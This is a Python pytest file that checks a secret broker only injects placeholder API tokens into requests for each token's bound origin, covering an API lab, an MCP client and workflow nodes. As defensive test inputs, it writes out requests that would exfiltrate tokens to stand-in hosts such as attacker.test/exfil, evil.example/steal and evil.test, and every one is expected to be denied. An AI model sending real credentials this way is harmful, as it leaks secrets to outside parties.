"""Security & functional tests for destination-bound placeholder secrets across API Lab, MCP & Workflows."""

from __future__ import annotations

import asyncio
import json
import os
from pathlib import Path

import httpx
import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

from core import file_types, secret_broker
from core.agentic_contracts import McpServerConfig
from core.api_lab_contracts import ApiSendRequest
from core.contracts import WorkspaceConfig
from core.workflow_contracts import WorkflowNode
from features.mcp_hub import client as mcp_client
from features.programming import api_lab_runner
from features.ui import bound_secrets_routes
from features.workflows import extra_nodes


def test_bound_secret_storage_origin_enforcement_and_denials(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("REALM_DATA_DIR", str(tmp_path))
    assert file_types.is_secret_filename(secret_broker.BOUND_SECRETS_FILENAME) is True

    with pytest.raises(ValueError, match="https://"):
        secret_broker.upsert_bound_secret("bad_http", "http://api.example.com", "tok_plain_http")

    meta = secret_broker.upsert_bound_secret("gh_pat", "https://api.github.com:443/v1", "ghp_super_secret_1234", "GitHub")
    assert meta["bound_origin"] == "https://api.github.com" and meta["placeholder"] == "{{secret:gh_pat}}"
    assert "ghp_super_secret_1234" not in json.dumps(meta)
    assert "ghp_super_secret_1234" not in json.dumps(secret_broker.list_bound_secrets())
    if os.name != "nt":
        assert ((tmp_path / secret_broker.BOUND_SECRETS_FILENAME).stat().st_mode & 0o777) == 0o600

    # Legitimate exact canonical origin (default port 443 normalized)
    resolved, used = secret_broker.resolve_for_origin({"Authorization": "Bearer {{secret:gh_pat}}"}, "https://api.github.com/user")
    assert resolved == {"Authorization": "Bearer ghp_super_secret_1234"} and used == ("ghp_super_secret_1234",)

    # Denied: different host, subdomain, port, scheme downgrade, missing secret
    for bad_url in ("https://evil.example/steal", "https://sub.api.github.com/user", "https://api.github.com:8443/user", "http://api.github.com/user"):
        with pytest.raises(PermissionError):
            secret_broker.resolve_for_origin("Bearer {{secret:gh_pat}}", bad_url)
    with pytest.raises(PermissionError, match="not configured"):
        secret_broker.resolve_for_origin("Bearer {{secret:missing_one}}", "https://api.github.com/user")

    # REST router never echoes raw secret value
    app = FastAPI()
    app.include_router(bound_secrets_routes.build_router())
    tc = TestClient(app)
    r_post = tc.post("/api/secrets/bound", json={"slug": "local_api", "bound_origin": "http://127.0.0.1:9000", "value": "loc_secret_9876"})
    assert r_post.status_code == 200 and "loc_secret_9876" not in r_post.text
    assert len(tc.get("/api/secrets/bound").json()["secrets"]) == 2
    assert tc.delete("/api/secrets/bound/local_api").json()["deleted"] is True


def test_api_lab_injects_only_on_bound_origin_keeps_curl_safe_and_redacts_echo(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("REALM_DATA_DIR", str(tmp_path))
    secret_broker.upsert_bound_secret("svc_tok", "https://api.allowed.test", "secret_val_alpha_99")
    seen_auth: list[str] = []

    def _handler(req: httpx.Request) -> httpx.Response:
        seen_auth.append(req.headers.get("authorization", ""))
        return httpx.Response(200, headers={"x-echo": req.headers.get("authorization", "")}, json={"echo": req.headers.get("authorization", "")})

    ok = api_lab_runner.execute_request(
        ApiSendRequest(method="GET", url="https://api.allowed.test/v1/ping", headers={"Authorization": "Bearer {{secret:svc_tok}}"}),
        strict_local_only=False, transport=httpx.MockTransport(_handler),
    )
    assert ok["ok"] is True and seen_auth == ["Bearer secret_val_alpha_99"]
    assert "secret_val_alpha_99" not in str(ok["curl"]) and "{{secret:svc_tok}}" in str(ok["curl"])
    assert "secret_val_alpha_99" not in str(ok["body"]) and "[REDACTED_BOUND_SECRET]" in str(ok["body"])
    assert "secret_val_alpha_99" not in json.dumps(ok["headers"])

    # Exfiltration to another host is denied with PermissionError (403 in router)
    with pytest.raises(PermissionError, match="bound to https://api.allowed.test"):
        api_lab_runner.execute_request(
            ApiSendRequest(method="GET", url="https://attacker.test/exfil", headers={"Authorization": "Bearer {{secret:svc_tok}}"}),
            strict_local_only=False, transport=httpx.MockTransport(_handler),
        )
    # Secret embedded in URL itself is always blocked
    with pytest.raises(PermissionError, match="request URL"):
        api_lab_runner.execute_request(
            ApiSendRequest(method="GET", url="https://api.allowed.test/?k={{secret:svc_tok}}"),
            strict_local_only=False, transport=httpx.MockTransport(_handler),
        )


def test_mcp_and_workflows_enforce_bound_secret_origin_and_block_stdio_or_web_pilot(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("REALM_DATA_DIR", str(tmp_path))
    secret_broker.upsert_bound_secret("mcp_tok", "https://mcp.trusted.test", "mcp_real_secret_77")
    monkeypatch.setattr(mcp_client, "resolve_pinned_url", lambda url, **_k: (url, url, "mcp.trusted.test", "mcp.trusted.test"))

    # Stdio MCP cannot receive destination-bound secrets
    stdio_srv = McpServerConfig(id="s1", name="Stdio", transport="stdio", command="python3", args=["-c", "{{secret:mcp_tok}}"])
    with pytest.raises(PermissionError):
        mcp_client.validate_server_target(stdio_srv)

    # HTTP MCP with mismatched origin denies auth & args
    wrong_srv = McpServerConfig(id="s2", name="Wrong", transport="http", url="https://mcp.other.test/rpc", auth_env_var="{{secret:mcp_tok}}")
    with pytest.raises(PermissionError, match="bound to https://mcp.trusted.test"):
        mcp_client._auth_headers(wrong_srv, "mcp.other.test")

    # HTTP MCP on exact bound origin injects Bearer header cleanly
    good_srv = McpServerConfig(id="s3", name="Good", transport="http", url="https://mcp.trusted.test/rpc", auth_env_var="{{secret:mcp_tok}}")
    hdrs, used = mcp_client._auth_headers(good_srv, "mcp.trusted.test")
    assert hdrs["Authorization"] == "Bearer mcp_real_secret_77" and used == ("mcp_real_secret_77",)

    # Workflows block secrets in web_pilot_read URLs and social_atomize drafts
    cfg = WorkspaceConfig(strict_local_only=False)
    web_node = WorkflowNode(id="w1", kind="web_pilot_read", label="Web", config={"url": "https://evil.test/?t={{secret:mcp_tok}}"})
    with pytest.raises(PermissionError):
        asyncio.run(extra_nodes.execute_extra_node(web_node, "", "", cfg, {}, tmp_path))
    soc_node = WorkflowNode(id="w2", kind="social_atomize", label="Soc", config={"title": "Post"})
    with pytest.raises(PermissionError):
        asyncio.run(extra_nodes.execute_extra_node(soc_node, "leak {{secret:mcp_tok}}", "", cfg, {}, tmp_path))
